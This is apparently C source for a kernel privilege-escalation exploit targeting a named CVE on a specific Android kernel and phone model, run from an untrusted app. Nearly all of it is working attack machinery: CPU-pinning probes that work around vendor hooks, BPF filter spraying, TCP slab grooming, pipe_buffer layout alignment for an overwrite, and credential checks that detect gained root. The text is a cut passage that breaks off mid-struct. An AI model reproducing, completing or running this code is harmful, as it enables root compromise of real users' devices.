/*
 * CVE-2026-143204 — 6.18.21 race/leak/reclaim engine (profile driven).
 *
 * Target: 6.18.21-android17-5-g5489049a8442-ab16881216-4k (OnePlus 16 /
 * PYB110), app context (untrusted_app_34), uid 10523, seccomp=1.
 *
 * Mechanics follow the public research by Hyunwoo Kim (@v4bel); own
 * implementation (see NOTICE).
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <limits.h>
#include <linux/filter.h>
#include <linux/sock_diag.h>
#include <linux/tcp.h>
#include <net/if.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <grp.h>
#include <sys/prctl.h>
#include <time.h>
#include <unistd.h>
#include <sys/reboot.h>

#ifndef BPF_MAXINSNS
#define BPF_MAXINSNS 4096
#endif

#ifndef IP_MINTTL
#define IP_MINTTL 21
#endif

/* 32-bit ARM compat build support.
 *
 * 1) Small top-down mmap(NULL) on arm64 6.18 compat tasks can land in the
 *    compat-vector gap above TASK_SIZE_32 and fault on access; use a low
 *    explicit hint for 32-bit builds.
 * 2) The static armv7 musl toolchain we build with (zig cc) defines
 *    __ILP32__ and pairs 64-bit time_t objects with time32 syscalls for
 *    clock_gettime/nanosleep/clock_nanosleep/futex/timerfd_settime.
 *    Route every timeout path through the kernel time64 syscalls instead.
 * 3) The 32-bit process is also a deliberate compatibility path for
 *    Xiaomi metis cluster-affinity kernels: android_vh_sched_setaffinity_
 *    early skips non-compat tasks, while TIF_32BIT tasks fall through to
 *    the native sched_setaffinity() implementation (PINPROBE verifies). */
#if defined(__SIZEOF_POINTER__) && __SIZEOF_POINTER__ == 4
#define UAR32_TIME64 1
#ifndef SYS_clock_gettime64
#define SYS_clock_gettime64 403
#endif
#ifndef SYS_clock_nanosleep_time64
#define SYS_clock_nanosleep_time64 407
#endif
#ifndef SYS_timerfd_settime64
#define SYS_timerfd_settime64 411
#endif
#ifndef SYS_futex_time64
#define SYS_futex_time64 422
#endif
#define UAR_SYS_FUTEX SYS_futex_time64
#else
#define UAR_SYS_FUTEX SYS_futex
#endif

static void *mmap_compat(size_t length, int prot, int flags)
{
#if defined(UAR32_TIME64)
	static uintptr_t next_hint = 0x20000000UL;
	void *mapped = mmap((void *)next_hint, length, prot, flags, -1, 0);

	if (mapped != MAP_FAILED)
		next_hint += ((length + 4095UL) & ~4095UL) + 4096UL;
	return mapped;
#else
	return mmap(NULL, length, prot, flags, -1, 0);
#endif
}

#if defined(UAR32_TIME64)
struct uar32_ktimespec {
	int64_t sec;
	int64_t nsec;
};

static int uar32_clock_gettime(clockid_t clock_id, struct timespec *ts)
{
	struct uar32_ktimespec k;
	long r = syscall(SYS_clock_gettime64, clock_id, &k);

	if (r < 0)
		return -1;
	ts->tv_sec = (time_t)k.sec;
	ts->tv_nsec = (long)k.nsec;
	return 0;
}

static int uar32_clock_nanosleep(clockid_t clock_id, int flags,
				 const struct timespec *req,
				 struct timespec *rem)
{
	struct uar32_ktimespec k;
	long r;

	(void)rem;
	k.sec = (int64_t)req->tv_sec;
	k.nsec = (int64_t)req->tv_nsec;
	r = syscall(SYS_clock_nanosleep_time64, clock_id, flags, &k, NULL);
	return r < 0 ? -1 : 0;
}

static int uar32_sleep_ts(const struct timespec *req)
{
	struct uar32_ktimespec k;
	long r;

	k.sec = (int64_t)req->tv_sec;
	k.nsec = (int64_t)req->tv_nsec;
	do {
		r = syscall(SYS_clock_nanosleep_time64, CLOCK_MONOTONIC, 0,
			    &k, NULL);
	} while (r < 0 && errno == EINTR);
	return r < 0 ? -1 : 0;
}

static int uar32_usleep(unsigned int usec)
{
	struct uar32_ktimespec k;

	k.sec = (int64_t)(usec / 1000000U);
	k.nsec = (int64_t)(usec % 1000000U) * 1000;
	return syscall(SYS_clock_nanosleep_time64, CLOCK_MONOTONIC, 0,
		       &k, NULL) < 0 ? -1 : 0;
}

static int uar32_timerfd_settime(int fd, int flags,
				 const struct itimerspec *its)
{
	struct uar32_ktimespec k[2];

	k[0].sec = (int64_t)its->it_interval.tv_sec;
	k[0].nsec = (int64_t)its->it_interval.tv_nsec;
	k[1].sec = (int64_t)its->it_value.tv_sec;
	k[1].nsec = (int64_t)its->it_value.tv_nsec;
	return syscall(SYS_timerfd_settime64, fd, flags, k, NULL) < 0 ? -1 : 0;
}

#define clock_gettime(id, ts) uar32_clock_gettime((id), (ts))
#define clock_nanosleep(id, fl, req, rem) \
	uar32_clock_nanosleep((id), (fl), (req), (rem))
#define nanosleep(req, rem) uar32_sleep_ts(req)
#define usleep(us) uar32_usleep(us)
#define timerfd_settime(fd, fl, its, old) \
	uar32_timerfd_settime((fd), (fl), (its))
#endif

#define CBPF_HOT_INSNS 4082U
#define CBPF_PAY_OFFSET_INSNS 2048U
static unsigned int lab_filter_len = 4096U;
static void (*distinct_dual_prefill_hook)(int cpu);
static void (*distinct_dual_flush_hook)(void);
/* Executed by the q_lane sender thread on q_cpu shortly before the race
 * starts, timed against old.storm_expire_ns so its controlled fclone slab
 * is not exposed to background TCP allocations during the storm wait. */
static int (*distinct_dual_qslot_hook)(void);
/* Drains the final 32 probe guards on the q_lane sender thread right after
 * lane->go (set after the storm starts and the morph completes), so slots in
 * the active slab are opened only microseconds before Q's connect/send. */
static int (*distinct_dual_qslot_release_hook)(void);
static unsigned char *lab_old_payload;
static size_t lab_old_payload_len;
static unsigned int lab_old_delay_us;
static unsigned int lab_port_shift;
#define LOST_LEN 96U
#define OOO_LEN 64U
#define PIPE_FILL_LEN 8193U
#define EXPECTED_PIPE_CAPACITY 65536
#define MAX_PIPE_COUNT 8192U
#define FD_RESERVE 48U
#define GLOBAL_RUNTIME_SEC 240U
#define CONNECT_TIMEOUT_MS 500U
#define BARRIER_TIMEOUT_MS 2000U
#define RETRANSMIT_TIMEOUT_MS 30000U
#define RACE_DELAY_US 8U

struct pair {
	int tx;
	int rx;
};

struct pipe_buffer_layout {
	void *page;
	uint32_t offset;
	uint32_t len;
	const void *ops;
	uint32_t flags;
	unsigned long private_value;
};

#if __SIZEOF_POINTER__ == 8
_Static_assert(sizeof(void *) == 8, "this probe targets the x86-64 guest");
_Static_assert(sizeof(struct pipe_buffer_layout) == 40,
	       "unexpected x86-64 pipe_buffer size");
_Static_assert(2U * sizeof(struct pipe_buffer_layout) +
	       offsetof(struct pipe_buffer_layout, ops) == LOST_LEN,
	       "L length must align B with pipe_buffer[2].ops");
#endif

struct cred_snapshot {
	unsigned int uid[4];
	unsigned int gid[4];
	uint64_t cap_inh;
	uint64_t cap_prm;
	uint64_t cap_eff;
	uint64_t cap_bnd;
	uint64_t cap_amb;
	bool have_uid;
	bool have_gid;
	bool have_cap_inh;
	bool have_cap_prm;
	bool have_cap_eff;
	bool have_cap_bnd;
	bool have_cap_amb;
};

struct aux_sender_arg {
	struct pair *pair;
	int cpu;
};

static uint64_t global_deadline_ns;
static volatile sig_atomic_t interrupted;

static inline void cpu_relax_local(void)
{
#if defined(__x86_64__) || defined(__i386__)
	__asm__ __volatile__("pause" ::: "memory");
#else
	atomic_signal_fence(memory_order_seq_cst);
#endif
}

static uint64_t monotonic_ns(void)
{
	struct timespec now;

	if (clock_gettime(CLOCK_MONOTONIC, &now) != 0) {
		perror("clock_gettime");
		exit(EXIT_FAILURE);
	}
	return (uint64_t)now.tv_sec * UINT64_C(1000000000) +
	       (uint64_t)now.tv_nsec;
}

static uint64_t deadline_after_ms(unsigned int milliseconds)
{
	uint64_t local = monotonic_ns() +
		(uint64_t)milliseconds * UINT64_C(1000000);

	return local < global_deadline_ns ? local : global_deadline_ns;
}

static bool stopping(void)
{
	return interrupted != 0 || monotonic_ns() >= global_deadline_ns;
}

static void signal_handler(int signal_number)
{
	(void)signal_number;
	interrupted = 1;
}

static void install_signal_handlers(void)
{
	struct sigaction action;

	memset(&action, 0, sizeof(action));
	action.sa_handler = signal_handler;
	sigemptyset(&action.sa_mask);
	if (sigaction(SIGALRM, &action, NULL) != 0 ||
	    sigaction(SIGINT, &action, NULL) != 0 ||
	    sigaction(SIGTERM, &action, NULL) != 0) {
		perror("sigaction");
		exit(EXIT_FAILURE);
	}
	action.sa_handler = SIG_IGN;
	if (sigaction(SIGPIPE, &action, NULL) != 0) {
		perror("sigaction(SIGPIPE)");
		exit(EXIT_FAILURE);
	}
}

static int parse_status_hex(const char *line, const char *prefix,
			    uint64_t *value)
{
	const char *number;
	char *end = NULL;
	unsigned long long parsed;

	if (strncmp(line, prefix, strlen(prefix)) != 0)
		return 0;
	number = line + strlen(prefix);
	errno = 0;
	parsed = strtoull(number, &end, 16);
	if (errno != 0 || end == number)
		return -1;
	*value = (uint64_t)parsed;
	return 1;
}

static int read_credentials(struct cred_snapshot *credentials)
{
	FILE *status;
	char line[256];

	memset(credentials, 0, sizeof(*credentials));
	status = fopen("/proc/self/status", "re");
	if (status == NULL)
		return -1;
	while (fgets(line, sizeof(line), status) != NULL) {
		int parsed;

		if (sscanf(line, "Uid:%u%u%u%u", &credentials->uid[0],
			   &credentials->uid[1], &credentials->uid[2],
			   &credentials->uid[3]) == 4) {
			credentials->have_uid = true;
			continue;
		}
		if (sscanf(line, "Gid:%u%u%u%u", &credentials->gid[0],
			   &credentials->gid[1], &credentials->gid[2],
			   &credentials->gid[3]) == 4) {
			credentials->have_gid = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapInh:", &credentials->cap_inh);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_inh = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapPrm:", &credentials->cap_prm);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_prm = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapEff:", &credentials->cap_eff);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_eff = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapBnd:", &credentials->cap_bnd);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_bnd = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapAmb:", &credentials->cap_amb);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_amb = true;
		}
	}
	if (ferror(status) != 0)
		goto malformed;
	fclose(status);
	if (!credentials->have_uid || !credentials->have_gid ||
	    !credentials->have_cap_inh || !credentials->have_cap_prm ||
	    !credentials->have_cap_eff || !credentials->have_cap_bnd ||
	    !credentials->have_cap_amb) {
		errno = EPROTO;
		return -1;
	}
	return 0;

malformed:
	fclose(status);
	errno = EPROTO;
	return -1;
}

static bool credentials_are_safe(const struct cred_snapshot *credentials)
{
	const uint64_t full_bounding_set = UINT64_C(0x1ffffffffff);
	unsigned int i;

	(void)full_bounding_set;
	for (i = 0; i < 4; i++) {
		if (credentials->uid[i] == 0U || credentials->gid[i] == 0U)
			return false;
	}
	return credentials->cap_inh == 0 && credentials->cap_prm == 0 &&
	       credentials->cap_eff == 0 &&
	       credentials->cap_amb == 0;
}

static int check_inherited_fds(void)
{
	bool standard_seen[3] = { false, false, false };
	unsigned int extra = 0U;
	struct dirent *entry;
	DIR *directory;
	int scan_fd;
	int saved = 0;

	directory = opendir("/proc/self/fd");
	if (directory == NULL)
		return errno;
	scan_fd = dirfd(directory);
	if (scan_fd < 0) {
		saved = errno != 0 ? errno : EIO;
		goto out;
	}
	errno = 0;
	while ((entry = readdir(directory)) != NULL) {
		char *end = NULL;
		long descriptor;

		if (entry->d_name[0] == '.')
			continue;
		errno = 0;
		descriptor = strtol(entry->d_name, &end, 10);
		if (errno != 0 || end == entry->d_name || *end != '\0' ||
		    descriptor < 0 || descriptor > INT_MAX) {
			saved = EPROTO;
			goto out;
		}
		if ((int)descriptor == scan_fd)
			continue;
		if (descriptor <= 2) {
			standard_seen[descriptor] = true;
			continue;
		}
		extra++;
	}
	if (errno != 0) {
		saved = errno;
		goto out;
	}
	if (!standard_seen[0] || !standard_seen[1] || !standard_seen[2])
		saved = EBADF;
out:
	if (closedir(directory) != 0 && saved == 0)
		saved = errno != 0 ? errno : EIO;
	return saved;
}

static int check_initial_namespaces(void)
{
	static const struct {
		const char *name;
		ino_t inode;
	} expected[] = {
		{ "user", (ino_t)4026531837U },
		{ "net", (ino_t)4026531833U },
	};
	struct stat self_namespace;
	char self_path[64];
	unsigned int i;

	for (i = 0; i < sizeof(expected) / sizeof(expected[0]); i++) {
		if (snprintf(self_path, sizeof(self_path), "/proc/self/ns/%s",
			     expected[i].name) >= (int)sizeof(self_path))
			return ENAMETOOLONG;
		if (stat(self_path, &self_namespace) != 0)
			return errno != 0 ? errno : EIO;
		if (self_namespace.st_ino != expected[i].inode)
			return EPERM;
	}
	return 0;
}

static int check_loopback_up(void)
{
	struct if_nameindex *interfaces;
	struct if_nameindex *entry;
	struct ifreq request;
	unsigned int interface_count = 0;
	bool found_loopback = false;
	int descriptor;
	int saved;

	interfaces = if_nameindex();
	if (interfaces == NULL)
		return errno != 0 ? errno : EIO;
	for (entry = interfaces; entry->if_index != 0 && entry->if_name != NULL;
	     entry++) {
		interface_count++;
		if (strcmp(entry->if_name, "lo") == 0)
			found_loopback = true;
	}
	if_freenameindex(interfaces);
	(void)interface_count;
	if (!found_loopback)
		return ENETUNREACH;

	descriptor = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
	if (descriptor < 0)
		return errno;
	memset(&request, 0, sizeof(request));
	(void)snprintf(request.ifr_name, sizeof(request.ifr_name), "lo");
	if (ioctl(descriptor, SIOCGIFFLAGS, &request) != 0) {
		saved = errno;
		close(descriptor);
		return saved;
	}
	close(descriptor);
	if ((request.ifr_flags & IFF_LOOPBACK) == 0 ||
	    (request.ifr_flags & IFF_UP) == 0)
		return ENETDOWN;
	return 0;
}

static int pin_current_thread(int cpu)
{
	cpu_set_t set;

	if (cpu < 0)
		return EINVAL;
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof(set), &set) != 0)
		return errno;
	return 0;
}

/* CPU pinning is load-bearing for Stage A (same-CPU fclone freelist for
 * the aux B reclaim, same-CPU order-3 page free/reuse for the pipe ring).
 * Vendor kernels may install android_vh_sched_setaffinity_early and return
 * success from sched_setaffinity() without applying the requested mask
 * (e.g. Xiaomi 6.18.21 gc3cd730ba182).  Probe once with a readback so the
 * chain can report the condition and pick only CPUs that actually pin. */
static unsigned long long g_pin_strict_mask;
static bool g_pin_strict_valid;

static unsigned long long pin_current_mask(void)
{
	cpu_set_t effective;
	unsigned long long mask = 0;
	int cpu;

	CPU_ZERO(&effective);
	if (sched_getaffinity(0, sizeof(effective), &effective) != 0)
		return 0;
	for (cpu = 0; cpu < 64; cpu++)
		if (CPU_ISSET(cpu, &effective))
			mask |= UINT64_C(1) << cpu;
	return mask;
}

static int pin_cpu_strict(int cpu)
{
	if (cpu < 0 || cpu >= 8)
		return 0;
	if (g_pin_strict_valid &&
	    (g_pin_strict_mask & (UINT64_C(1) << cpu)) == 0)
		return 0;
	return 1;
}

static void pin_check_effective(int cpu, const char *point)
{
	unsigned long long effective;

	if (cpu < 0 || cpu >= 64)
		return;
	effective = pin_current_mask();
	if (effective != (UINT64_C(1) << cpu))
		fprintf(stderr,
			"PIN_MISMATCH point=%s want=%d cpu=%d eff=0x%llx\n",
			point, cpu, sched_getcpu(), effective);
}

static int pin_probe_and_report(void)
{
	cpu_set_t original;
	cpu_set_t set;
	unsigned long long allowed = 0;
	unsigned long long ret_ok = 0;
	unsigned long long strict = 0;
	int count = 0;
	int cpu;

	CPU_ZERO(&original);
	if (sched_getaffinity(0, sizeof(original), &original) != 0) {
		fprintf(stderr, "PINPROBE failed errno=%d\n", errno);
		return -1;
	}
	for (cpu = 0; cpu < 64; cpu++) {
		if (!CPU_ISSET(cpu, &original))
			continue;
		allowed |= UINT64_C(1) << cpu;
		if (cpu >= 8)
			continue;
		CPU_ZERO(&set);
		CPU_SET(cpu, &set);
		if (sched_setaffinity(0, sizeof(set), &set) != 0)
			continue;
		ret_ok |= UINT64_C(1) << cpu;
		if (pin_current_mask() == (UINT64_C(1) << cpu)) {
			strict |= UINT64_C(1) << cpu;
			count++;
		}
	}
	(void)sched_setaffinity(0, sizeof(original), &original);
	g_pin_strict_mask = strict;
	g_pin_strict_valid = true;
	fprintf(stderr,
		"PINPROBE allowed=0x%llx ret_ok=0x%llx strict=0x%llx count=%d cpu_now=%d\n",
		allowed, ret_ok, strict, count, sched_getcpu());
	if (count == 0 && ret_ok != 0)
		fprintf(stderr,
			"PIN_SKIP sched_setaffinity success without effect (vendor hook?)\n");
	return count;
}

static struct sock_filter filter_instruction(uint16_t code, uint8_t jt,
					      uint8_t jf, uint32_t k)
{
	struct sock_filter instruction;

	instruction.code = code;
	instruction.jt = jt;
	instruction.jf = jf;
	instruction.k = k;
	return instruction;
}

static int attach_hot_filter(int descriptor,
			     const struct sock_filter *filter)
{
	struct sock_fprog program = {
		.len = (unsigned short)lab_filter_len,
		.filter = (struct sock_filter *)(uintptr_t)filter,
	};

	if (setsockopt(descriptor, SOL_SOCKET, SO_ATTACH_FILTER, &program,
		       sizeof(program)) != 0)
		return errno;
	return 0;
}

static int detach_filter(int descriptor)
{
	int zero = 0;

	if (setsockopt(descriptor, SOL_SOCKET, SO_DETACH_FILTER, &zero,
		       sizeof(zero)) != 0)
		return errno;
	return 0;
}

static int set_integer_option(int descriptor, int level, int option,
			      int value)
{
	if (setsockopt(descriptor, level, option, &value, sizeof(value)) != 0)
		return errno;
	return 0;
}

static int connect_until(int descriptor, const struct sockaddr *address,
			 socklen_t address_length, uint64_t deadline_ns)
{
	unsigned int attempts = 0;

	for (;;) {
		int result = connect(descriptor, address, address_length);

		if (result == 0 || (result < 0 && errno == EISCONN))
			return 0;
		if (result < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		if (++attempts >= 128U)
			break;
		cpu_relax_local();
	}
	for (;;) {
		struct pollfd poll_descriptor = {
			.fd = descriptor,
			.events = POLLOUT,
		};
		uint64_t now = monotonic_ns();
		int timeout;
		int result;
		int socket_error = 0;
		socklen_t error_length = sizeof(socket_error);

		if (interrupted != 0 || now >= deadline_ns)
			return ETIMEDOUT;
		timeout = (int)((deadline_ns - now + UINT64_C(999999)) /
				UINT64_C(1000000));
		if (timeout < 1)
			timeout = 1;
		result = poll(&poll_descriptor, 1, timeout);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (result == 0)
			return ETIMEDOUT;
		if (getsockopt(descriptor, SOL_SOCKET, SO_ERROR, &socket_error,
			       &error_length) != 0)
			return errno;
		return socket_error;
	}
}

static int accept_until(int listener, uint64_t deadline_ns)
{
	unsigned int attempts = 0;

	for (;;) {
		int descriptor = accept4(listener, NULL, NULL,
					 SOCK_NONBLOCK | SOCK_CLOEXEC);

		if (descriptor >= 0)
			return descriptor;
		if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
			return -errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return -ETIMEDOUT;
		if (++attempts >= 128U)
			break;
		cpu_relax_local();
	}
	for (;;) {
		struct pollfd descriptor = { .fd = listener, .events = POLLIN };
		uint64_t now = monotonic_ns();
		int timeout;
		int result;
		int accepted;

		if (interrupted != 0 || now >= deadline_ns)
			return -ETIMEDOUT;
		timeout = (int)((deadline_ns - now + UINT64_C(999999)) /
				UINT64_C(1000000));
		if (timeout < 1)
			timeout = 1;
		result = poll(&descriptor, 1, timeout);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return -errno;
		}
		if (result == 0)
			return -ETIMEDOUT;
		accepted = accept4(listener, NULL, NULL,
				   SOCK_NONBLOCK | SOCK_CLOEXEC);
		if (accepted >= 0)
			return accepted;
		if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
			return -errno;
	}
}

static int make_listener(const struct sock_filter *filter, bool deferred,
			 struct sockaddr_in *bound_address)
{
	struct sockaddr_in address;
	socklen_t address_length = sizeof(*bound_address);
	int descriptor;
	int error_number;
	int one = 1;

	descriptor = socket(AF_INET,
			    SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (descriptor < 0)
		return -errno;
	if (setsockopt(descriptor, SOL_SOCKET, SO_REUSEADDR, &one,
		       sizeof(one)) != 0 ||
	    setsockopt(descriptor, IPPROTO_TCP, TCP_NODELAY, &one,
		       sizeof(one)) != 0) {
		error_number = errno;
		goto failure;
	}
	if (deferred &&
	    setsockopt(descriptor, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one,
		       sizeof(one)) != 0) {
		error_number = errno;
		goto failure;
	}
	memset(&address, 0, sizeof(address));
	address.sin_family = AF_INET;
	address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	if (bind(descriptor, (struct sockaddr *)&address, sizeof(address)) != 0 ||
	    listen(descriptor, 64) != 0) {
		error_number = errno;
		goto failure;
	}
	if (filter != NULL) {
		error_number = attach_hot_filter(descriptor, filter);
		if (error_number != 0)
			goto failure;
	}
	if (getsockname(descriptor, (struct sockaddr *)bound_address,
			&address_length) != 0) {
		error_number = errno;
		goto failure;
	}
	return descriptor;

failure:
	close(descriptor);
	return -error_number;
}

static int make_aux_pair(const struct sock_filter *filter, struct pair *pair)
{
	struct sockaddr_in address;
	int listener;
	int error_number;
	int accepted;

	pair->tx = -1;
	pair->rx = -1;
	listener = make_listener(NULL, false, &address);
	if (listener < 0)
		return -listener;
	pair->tx = socket(AF_INET,
			  SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (pair->tx < 0) {
		error_number = errno;
		goto failure;
	}
	error_number = set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	error_number = connect_until(pair->tx, (struct sockaddr *)&address,
				     sizeof(address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0) {
		fprintf(stderr, "DBG aux connect_until rc=%d\n", error_number);
		goto failure;
	}
	accepted = accept_until(listener, deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (accepted < 0) {
		fprintf(stderr, "DBG aux accept_until rc=%d\n", accepted);
		error_number = -accepted;
		goto failure;
	}
	pair->rx = accepted;
	error_number = set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0) {
		fprintf(stderr, "DBG aux nodelay rc=%d\n", error_number);
		goto failure;
	}
	error_number = attach_hot_filter(pair->rx, filter);
	if (error_number != 0) {
		fprintf(stderr, "DBG aux attach_filter rc=%d\n", error_number);
		goto failure;
	}
	close(listener);
	return 0;

failure:
	if (pair->rx >= 0)
		close(pair->rx);
	if (pair->tx >= 0)
		close(pair->tx);
	close(listener);
	pair->rx = -1;
	pair->tx = -1;
	return error_number;
}

static int send_once(int descriptor, const void *data, size_t length)
{
	ssize_t sent;

	do {
		sent = send(descriptor, data, length, MSG_DONTWAIT | MSG_NOSIGNAL);
	} while (sent < 0 && errno == EINTR && !stopping());
	if (sent == (ssize_t)length)
		return 0;
	return sent < 0 ? errno : EIO;
}

/* Queue a segment with TCP EOR set.  Used for the corked sub-MSS gap
 * segment L so the following B send cannot be coalesced into L's skb
 * (it must allocate a fresh fclone object on the focus CPU). */
static int send_once_eor(int descriptor, const void *data, size_t length)
{
	ssize_t sent;

	do {
		sent = send(descriptor, data, length,
			    MSG_DONTWAIT | MSG_NOSIGNAL | MSG_EOR);
	} while (sent < 0 && errno == EINTR && !stopping());
	if (sent == (ssize_t)length)
		return 0;
	return sent < 0 ? errno : EIO;
}

static void busy_wait_us(unsigned int microseconds)
{
	uint64_t end = monotonic_ns() +
		(uint64_t)microseconds * UINT64_C(1000);

	if (end > global_deadline_ns)
		end = global_deadline_ns;
	while (interrupted == 0 && monotonic_ns() < end)
		cpu_relax_local();
}

static int read_ooo_packets(int descriptor, unsigned int *packets)
{
	struct tcp_info information;
	socklen_t size = sizeof(information);

	memset(&information, 0, sizeof(information));
	if (getsockopt(descriptor, IPPROTO_TCP, TCP_INFO, &information,
		       &size) != 0)
		return errno;
	*packets = information.tcpi_rcv_ooopack;
	return 0;
}

static int read_socket_meminfo(int descriptor, unsigned int *rmem_bytes,
			       unsigned int *backlog_bytes)
{
	uint32_t information[SK_MEMINFO_VARS];
	socklen_t size = sizeof(information);

	memset(information, 0, sizeof(information));
	if (getsockopt(descriptor, SOL_SOCKET, SO_MEMINFO, information,
		       &size) != 0)
		return errno;
	if (size < (SK_MEMINFO_BACKLOG + 1U) * sizeof(information[0]))
		return EPROTO;
	*rmem_bytes = information[SK_MEMINFO_RMEM_ALLOC];
	*backlog_bytes = information[SK_MEMINFO_BACKLOG];
	return 0;
}

static int wait_for_queued_bytes(int descriptor, int required,
				 uint64_t deadline_ns, int *last_value)
{
	for (;;) {
		int queued = 0;

		if (ioctl(descriptor, FIONREAD, &queued) != 0)
			return errno;
		*last_value = queued;
		if (queued >= required)
			return 0;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		usleep(1000);
	}
}

static int consume_exact(int descriptor, size_t length)
{
	unsigned char buffer[LOST_LEN];
	size_t offset = 0;

	if (length > sizeof(buffer))
		return EINVAL;
	while (offset < length) {
		ssize_t received = recv(descriptor, buffer + offset,
					length - offset, MSG_DONTWAIT);

		if (received > 0) {
			offset += (size_t)received;
			continue;
		}
		if (received < 0 && errno == EINTR)
			continue;
		return received < 0 ? errno : ECONNRESET;
	}
	return 0;
}

static int wait_for_all_acked(int descriptor, uint64_t deadline_ns,
			      unsigned int *last_unacked)
{
	for (;;) {
		struct tcp_info information;
		socklen_t size = sizeof(information);

		memset(&information, 0, sizeof(information));
		if (getsockopt(descriptor, IPPROTO_TCP, TCP_INFO, &information,
			       &size) != 0)
			return errno;
		*last_unacked = information.tcpi_unacked;
		if (information.tcpi_unacked == 0)
			return 0;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		usleep(100);
	}
}

static unsigned int pipe_budget_from_rlimit(void)
{
	struct rlimit limit;
	uint64_t descriptors;

	if (getrlimit(RLIMIT_NOFILE, &limit) != 0)
		return 0;
	if (limit.rlim_cur < limit.rlim_max) {
		limit.rlim_cur = limit.rlim_max;
		if (setrlimit(RLIMIT_NOFILE, &limit) != 0)
			return 0;
	}
	descriptors = limit.rlim_cur == RLIM_INFINITY ?
		UINT64_C(1000000) : (uint64_t)limit.rlim_cur;
	if (descriptors <= FD_RESERVE)
		return 0;
	descriptors = (descriptors - FD_RESERVE) / 2U;
	if (descriptors > MAX_PIPE_COUNT)
		descriptors = MAX_PIPE_COUNT;
	return (unsigned int)descriptors;
}

static unsigned int create_pipes(int (*pipes)[2], unsigned int requested)
{
	unsigned int made = 0;

	while (made < requested && !stopping()) {
		int capacity;

		if (pipe2(pipes[made], O_CLOEXEC) != 0)
			break;
		capacity = fcntl(pipes[made][1], F_GETPIPE_SZ);
		if (capacity != EXPECTED_PIPE_CAPACITY) {
			close(pipes[made][0]);
			close(pipes[made][1]);
			break;
		}
		made++;
	}
	return made;
}

int leak_fill_one_pipe(int fd);
static uint64_t leak_user_page_value;
static volatile int lab_leak_hazardous;

static unsigned int fill_pipes(int (*pipes)[2], unsigned int made)
{
	unsigned int filled = 0;
	unsigned int i;

	for (i = 0; i < made && !stopping(); i++) {
		if (leak_fill_one_pipe(pipes[i][1]) != 0)
			break;
		filled++;
	}
	return filled;
}

#include <linux/futex.h>
#include <sys/syscall.h>
#define DISTINCT_MAX_ATTEMPTS 32U
#define DISTINCT_DEFAULT_ATTEMPTS 8U
#define DISTINCT_DEFAULT_DELAY_US 8U
#define DISTINCT_DEFAULT_LEAD_NS 10000U
#define DISTINCT_DEFAULT_Q_LAG_NS 0U
#define DISTINCT_DEFAULT_V_LAG_NS 0U
#define DISTINCT_PAY_OFFSETS 3900U
#define DISTINCT_BASE_PORT 20000U
#define DISTINCT_PORT_GAP 4096U
#define DISTINCT_FULL_PORT_SLOTS 40U
#define DISTINCT_FAST_CONNECTS 128U
#define DISTINCT_RETAIN_TIMEOUT_MS 65000
#define DISTINCT_FILTER_SLOT_MAX_X_DIVS \
	(CBPF_HOT_INSNS - DISTINCT_PAY_OFFSETS - 3U)
#define DISTINCT_MAX_X_DIVS 134U
#define DISTINCT_DEFAULT_X_DIVS 95U
_Static_assert(DISTINCT_MAX_X_DIVS <= DISTINCT_FILTER_SLOT_MAX_X_DIVS,
	       "DIV-X limit exceeds classic-BPF instruction slots");

_Static_assert(DISTINCT_BASE_PORT > 1024U,
	       "fixed race ports must be unprivileged");
_Static_assert(DISTINCT_BASE_PORT + DISTINCT_PORT_GAP +
	       (DISTINCT_FULL_PORT_SLOTS * 32U) + DISTINCT_MAX_ATTEMPTS <
	       32768U,
	       "all full-chain race ports must stay below ephemeral range");

struct distinct_config {
	unsigned int attempts;
	unsigned int delay_us;
	unsigned int lead_ns;
	unsigned int q_lag_ns;
	unsigned int v_lag_ns;
	unsigned int x_divs;
	unsigned int port_offset;
};

struct distinct_old_arg {
	atomic_int ready;
	atomic_int go;
	atomic_int cancel;
	atomic_int armed;
	atomic_int done;
	atomic_int error;
	atomic_int storm_armed;
	uint64_t storm_expire_ns;
	uint16_t port;
	int cpu;
	int fd;
	uint64_t send_start_ns;
	uint64_t send_end_ns;
